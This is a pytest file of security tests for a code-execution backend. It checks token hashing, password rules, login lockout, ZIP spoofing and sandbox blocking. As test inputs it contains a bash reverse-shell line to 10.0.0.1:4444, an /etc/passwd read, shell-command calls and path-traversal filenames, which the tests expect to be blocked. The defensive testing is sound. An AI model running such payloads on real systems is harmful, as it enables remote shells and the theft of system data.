"""Red-team security & hardening verification tests for CODEPILOT backend."""

from __future__ import annotations

import os
import sqlite3
import pytest
from fastapi.testclient import TestClient


@pytest.fixture(scope="module")
def client(tmp_path_factory):
    db_file = tmp_path_factory.mktemp("cp_sec") / "sec_test.db"
    os.environ["CODEPILOT_DB_PATH"] = str(db_file)
    os.environ["CODEPILOT_RATE_LIMIT_PER_MIN"] = "200"

    from app.db.database import init_db
    from app.main import app
    from app.registry.languages import language_registry
    from app.security.hardening import reset_security_state_for_tests

    init_db()
    reset_security_state_for_tests()
    language_registry.verify_all()
    with TestClient(app) as c:
        yield c, db_file
    os.environ.pop("CODEPILOT_DB_PATH", None)
    os.environ.pop("CODEPILOT_RATE_LIMIT_PER_MIN", None)


def test_sec_session_token_hashed_at_rest_and_weak_password_rejected(client):
    c, db_file = client

    # Weak password rejected
    weak = c.post("/api/auth/register", json={"username": "weakuser", "email": "weak@example.com", "password": "123"})
    assert weak.status_code in (400, 422)
    weak2 = c.post("/api/auth/register", json={"username": "weakuser", "email": "weak@example.com", "password": "onlyletters"})
    assert weak2.status_code == 400

    # Strong password succeeds and raw Bearer token is NEVER stored in SQLite!
    reg = c.post(
        "/api/auth/register",
        json={"username": "sec_alice", "email": "sec_alice@example.com", "password": "StrongPass99!"},
    )
    assert reg.status_code == 200
    raw_token = reg.json()["token"]

    conn = sqlite3.connect(str(db_file))
    stored_tokens = [row[0] for row in conn.execute("SELECT token FROM sessions").fetchall()]
    conn.close()
    assert raw_token not in stored_tokens
    assert all(len(t) == 64 for t in stored_tokens)  # SHA-256 hex digest

    # Token still authenticates validly
    me = c.get("/api/auth/me", headers={"Authorization": f"Bearer {raw_token}"})
    assert me.status_code == 200 and me.json()["username"] == "sec_alice"


def test_sec_brute_force_login_lockout(client):
    c, _ = client
    for i in range(4):
        r = c.post("/api/auth/login", json={"username_or_email": "sec_alice", "password": f"WrongPass{i}"})
        assert r.status_code == 401
    # 5th consecutive failure triggers 429 lockout
    r5 = c.post("/api/auth/login", json={"username_or_email": "sec_alice", "password": "WrongPass5"})
    assert r5.status_code == 429
    # Even valid password is blocked while locked out
    r6 = c.post("/api/auth/login", json={"username_or_email": "sec_alice", "password": "StrongPass99!"})
    assert r6.status_code == 429


def _sec_auth_headers(c: TestClient) -> dict[str, str]:
    tok = getattr(c, "_sec_runner_token", None)
    if not tok:
        r = c.post(
            "/api/auth/register",
            json={"username": "sec_runner", "email": "sec_runner@example.com", "password": "StrongPass99!"},
        )
        assert r.status_code == 200, r.text
        tok = r.json()["token"]
        setattr(c, "_sec_runner_token", tok)
    return {"Authorization": f"Bearer {tok}"}


@pytest.mark.parametrize(
    "lang_id,filename,payload",
    [
        ("python", "main.py", "import subprocess\nsubprocess.run(['whoami'])\n"),
        ("python", "main.py", "import os\nos.system('dir')\n"),
        ("python", "main.py", "print(open('/etc/passwd').read())\n"),
        ("javascript", "main.js", "const cp = require('child_process'); cp.execSync('whoami');\n"),
        ("c", "main.c", '#include <stdlib.h>\nint main(void){ system("whoami"); return 0; }\n'),
        ("bash", "main.sh", "bash -i >& /dev/tcp/10.0.0.1/4444 0>&1\n"),
    ],
)
def test_sec_sandbox_escape_attacks_blocked(client, lang_id, filename, payload):
    c, _ = client
    hdrs = _sec_auth_headers(c)
    sub = c.post(
        "/api/execute/submit",
        headers=hdrs,
        json={
            "language_id": lang_id,
            "source_code": payload,
            "filename": filename,
            "source_revision_id": f"rev_atk_{lang_id}",
        },
    )
    assert sub.status_code == 200
    jid = sub.json()["job_id"]
    res = c.get(f"/api/execute/{jid}/result", headers=hdrs).json()
    assert res["status"] == "FAILED"
    assert res["error_category"] == "VALIDATION_ERROR"
    assert "security policy" in res["stderr"].lower() or "blocked" in res["error"]["message"].lower()


def test_sec_owasp_headers_body_cap_and_posture_endpoint(client):
    c, _ = client
    posture = c.get("/api/security/posture")
    assert posture.status_code == 200
    body = posture.json()
    assert body["controls"]["session_tokens_hashed_at_rest"] == "SHA-256"
    assert posture.headers.get("content-security-policy") == "default-src 'none'; frame-ancestors 'none'"
    assert "geolocation=()" in (posture.headers.get("permissions-policy") or "")

    # Oversized Content-Length rejected with 413 before parsing
    big = c.post("/api/files/validate", headers={"Content-Length": str(20 * 1024 * 1024)}, content=b"{}")
    assert big.status_code == 413


def test_js_real_node_memory_profiler(client):
    c, _ = client
    hdrs = _sec_auth_headers(c)
    res = c.post(
        "/api/profiler/run",
        headers=hdrs,
        json={
            "language_id": "javascript",
            "source_code": "const arr = Array.from({length: 5000}, (_, i) => i * 2); console.log(arr.length);\n",
            "filename": "main.js",
            "source_revision_id": "rev_jsprof",
        },
    ).json()
    assert "Node.js" in res["measurement_mode"]
    assert res["measured"]["peak_memory_kb"] is not None and res["measured"]["peak_memory_kb"] > 0
    assert res["measured"]["duration_ms"] >= 0


def test_sec_profiler_sanitizes_filename_and_blocks_sandbox_escape(client):
    c, _ = client
    hdrs = _sec_auth_headers(c)
    # Path traversal filename must not escape workdir and still runs safely
    safe_res = c.post(
        "/api/profiler/run",
        headers=hdrs,
        json={
            "language_id": "python",
            "source_code": "print('safe_ok')\n",
            "filename": "../../evil.py",
            "source_revision_id": "rev_prof_trav",
        },
    )
    assert safe_res.status_code == 200
    body = safe_res.json()
    assert body["error"] is None
    assert "safe_ok" in body["measured"]["stdout"]

    # Sandbox escape in profiler must be blocked before execution
    blocked_res = c.post(
        "/api/profiler/run",
        headers=hdrs,
        json={
            "language_id": "python",
            "source_code": "import os\nos.system('whoami')\n",
            "filename": "main.py",
            "source_revision_id": "rev_prof_esc",
        },
    )
    assert blocked_res.status_code == 200
    b = blocked_res.json()
    assert b["error"] and "Blocked by sandbox security policy" in b["error"]


def test_sec_debugger_blocks_sandbox_escape_and_invalid_paths(client):
    c, _ = client
    hdrs = _sec_auth_headers(c)
    r = c.post(
        "/api/debugger/start",
        headers=hdrs,
        json={
            "language_id": "python",
            "entry_file": "main.py",
            "files": [{"path": "main.py", "content": "import os\nos.system('whoami')\n"}],
        },
    )
    assert r.status_code == 400
    assert "security policy" in r.json()["detail"].lower()

    # Traversal path returns 400 cleanly
    r2 = c.post(
        "/api/debugger/start",
        headers=hdrs,
        json={
            "language_id": "python",
            "entry_file": "../../evil.py",
            "files": [{"path": "main.py", "content": "x = 1\n"}],
        },
    )
    assert r2.status_code == 400


def test_sec_project_exec_guard_dedup_rename_409_and_zip_spoof(client):
    import io
    import struct
    import zipfile
    from app.projects.service import MAX_SINGLE_FILE_BYTES, extract_zip_safely

    c, _ = client
    reg = c.post(
        "/api/auth/register",
        json={"username": "sec_proj_usr", "email": "sec_proj@example.com", "password": "StrongPass99!"},
    )
    assert reg.status_code == 200
    headers = {"Authorization": f"Bearer {reg.json()['token']}"}

    # Duplicate normalized paths in create_project should deduplicate (last write wins) instead of 500
    proj = c.post(
        "/api/projects",
        headers=headers,
        json={
            "name": "Sec Proj",
            "primary_language": "python",
            "files": [
                {"path": "main.py", "content": "print('v1')\n"},
                {"path": "./main.py", "content": "print('v2')\n"},
                {"path": "helper.py", "content": "import subprocess\nsubprocess.run(['whoami'])\n"},
            ],
        },
    )
    assert proj.status_code == 200, proj.text
    pid = proj.json()["project"]["id"]
    files_by_path = {f["path"]: f["content"] for f in proj.json()["files"]}
    assert files_by_path["main.py"] == "print('v2')\n"

    # Executing project with malicious helper file must be blocked with VALIDATION_ERROR
    ex = c.post(f"/api/projects/{pid}/execute", headers=headers, json={"entry_point": "main.py"})
    assert ex.status_code == 200
    ex_body = ex.json()
    assert ex_body["status"] == "FAILED"
    assert ex_body["error_category"] == "VALIDATION_ERROR"
    assert "security policy" in ex_body["stderr"].lower()

    # Path traversal in entry_point returns HTTP 400
    ex_bad = c.post(f"/api/projects/{pid}/execute", headers=headers, json={"entry_point": "../../etc/passwd"})
    assert ex_bad.status_code == 400

    # Renaming a file onto an existing path returns HTTP 409
    ren = c.post(
        f"/api/projects/{pid}/files/rename",
        headers=headers,
        json={"old_path": "helper.py", "new_path": "main.py"},
    )
    assert ren.status_code == 409

    # Spoofed ZIP header claiming small file_size while actual decompressed bytes exceed MAX_SINGLE_FILE_BYTES
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", compression=zipfile.ZIP_DEFLATED) as zf:
        zf.writestr("big.txt", b"A" * (MAX_SINGLE_FILE_BYTES + 2048))
    raw_zip = buf.getvalue()
    # Tamper uncompressed size in headers to 10 bytes to simulate spoofed header
    actual_size_bytes = struct.pack("<I", MAX_SINGLE_FILE_BYTES + 2048)
    fake_size_bytes = struct.pack("<I", 10)
    tampered_zip = raw_zip.replace(actual_size_bytes, fake_size_bytes)
    try:
        extracted, warnings = extract_zip_safely(tampered_zip)
        assert extracted == []
        assert any("oversized" in w.lower() for w in warnings)
    except ValueError as exc:
        # Either bounded-read rejection or tampered-header BadZipFile -> ValueError (never 500 or OOM)
        assert "tampered" in str(exc).lower() or "zip" in str(exc).lower() or "limit" in str(exc).lower()

    # Valid-CRC ZIP exceeding MAX_SINGLE_FILE_BYTES is safely skipped by bounded read
    extracted2, warnings2 = extract_zip_safely(raw_zip)
    assert extracted2 == []
    assert any("oversized" in w.lower() for w in warnings2)


def test_sec_sql_attach_without_database_and_authorizer(client):
    import time
    from app.execution.sql_runner import _sqlite_authorizer

    c, _ = client
    hdrs = _sec_auth_headers(c)
    sub = c.post(
        "/api/execute/submit",
        headers=hdrs,
        json={
            "language_id": "sql",
            "source_code": "ATTACH 'evil.db' AS evil;\nSELECT 1;\n",
            "filename": "query.sql",
            "source_revision_id": "rev_sql_attach",
        },
    )
    assert sub.status_code == 200
    jid = sub.json()["job_id"]
    res = {}
    for _ in range(40):
        res = c.get(f"/api/execute/{jid}/result", headers=hdrs).json()
        if res.get("status") in ("COMPLETED", "FAILED", "TIMED_OUT"):
            break
        time.sleep(0.1)
    assert res["status"] == "FAILED"
    assert "forbidden" in (res["stderr"] or "").lower() or "attach" in (res["stderr"] or "").lower()

    # Authorizer directly denies ATTACH, DETACH, and load_extension
    assert _sqlite_authorizer(sqlite3.SQLITE_ATTACH, "evil.db", None, None, None) == sqlite3.SQLITE_DENY
    assert _sqlite_authorizer(sqlite3.SQLITE_DETACH, "evil", None, None, None) == sqlite3.SQLITE_DENY
    assert _sqlite_authorizer(sqlite3.SQLITE_FUNCTION, None, "load_extension", None, None) == sqlite3.SQLITE_DENY
    assert _sqlite_authorizer(sqlite3.SQLITE_SELECT, None, None, None, None) == sqlite3.SQLITE_OK


def test_sec_ai_provider_uses_header_and_scrubs_secrets():
    import asyncio
    from unittest.mock import AsyncMock, patch
    from app.ai import provider
    from app.config import settings

    secret_key = "SUPER_SECRET_GEMINI_KEY_XYZ"
    captured: dict = {}

    async def fake_post(self, url, headers=None, json=None, **kwargs):
        captured["url"] = url
        captured["headers"] = headers or {}
        raise RuntimeError(f"Upstream failure for key {secret_key} and ?key={secret_key}")

    with (
        patch.object(settings, "codepilot_ai_provider", "gemini"),
        patch.object(settings, "gemini_api_key", secret_key),
        patch("httpx.AsyncClient.post", new=fake_post),
    ):
        data, prov, err = asyncio.run(provider.call_llm_json("sys", "usr"))
        assert data is None
        assert prov == "deterministic-evidence-analyzer"
        assert "key=" not in captured["url"]
        assert captured["headers"].get("x-goog-api-key") == secret_key
        assert secret_key not in (err or "")
        assert "[REDACTED]" in (err or "")


def test_sec_password_policy_requirements_legacy_login_and_logout(client):
    from datetime import datetime, timezone
    from app.auth.security import hash_password

    c, db_file = client

    # Reject every missing requirement individually
    bad_passwords = [
        ("Ab1!xyz", (400, 422)),        # < 8 chars
        ("lowercase1!", (400,)),        # missing uppercase
        ("UPPERCASE1!", (400,)),        # missing lowercase
        ("NoDigitsHere!", (400,)),      # missing digit
        ("StrongPass99", (400,)),       # missing special character
    ]
    for idx, (pwd, expected_codes) in enumerate(bad_passwords):
        res = c.post(
            "/api/auth/register",
            json={"username": f"pw_bad_{idx}", "email": f"pw_bad_{idx}@example.com", "password": pwd},
        )
        assert res.status_code in expected_codes, (pwd, res.status_code, res.text)

    # Valid registration + duplicate rejection + /me + /logout
    ok_reg = c.post(
        "/api/auth/register",
        json={"username": "pw_good", "email": "pw_good@example.com", "password": "ValidUser#9"},
    )
    assert ok_reg.status_code == 200, ok_reg.text
    tok = ok_reg.json()["token"]
    assert c.get("/api/auth/me", headers={"Authorization": f"Bearer {tok}"}).status_code == 200

    dup = c.post(
        "/api/auth/register",
        json={"username": "pw_good", "email": "pw_good@example.com", "password": "ValidUser#9"},
    )
    assert dup.status_code == 409

    out = c.post("/api/auth/logout", headers={"Authorization": f"Bearer {tok}"})
    assert out.status_code == 200
    assert c.get("/api/auth/me", headers={"Authorization": f"Bearer {tok}"}).status_code == 401

    # Existing legacy account without uppercase/special char must still be able to log in
    conn = sqlite3.connect(str(db_file))
    conn.execute(
        "INSERT INTO users (id, username, email, password_hash, created_at) VALUES (?, ?, ?, ?, ?)",
        ("usr_legacy_1", "legacy_user", "legacy@example.com", hash_password("legacy12"), datetime.now(timezone.utc).isoformat()),
    )
    conn.commit()
    conn.close()

    leg_login = c.post("/api/auth/login", json={"username_or_email": "legacy_user", "password": "legacy12"})
    assert leg_login.status_code == 200, leg_login.text
    assert leg_login.json()["user"]["username"] == "legacy_user"


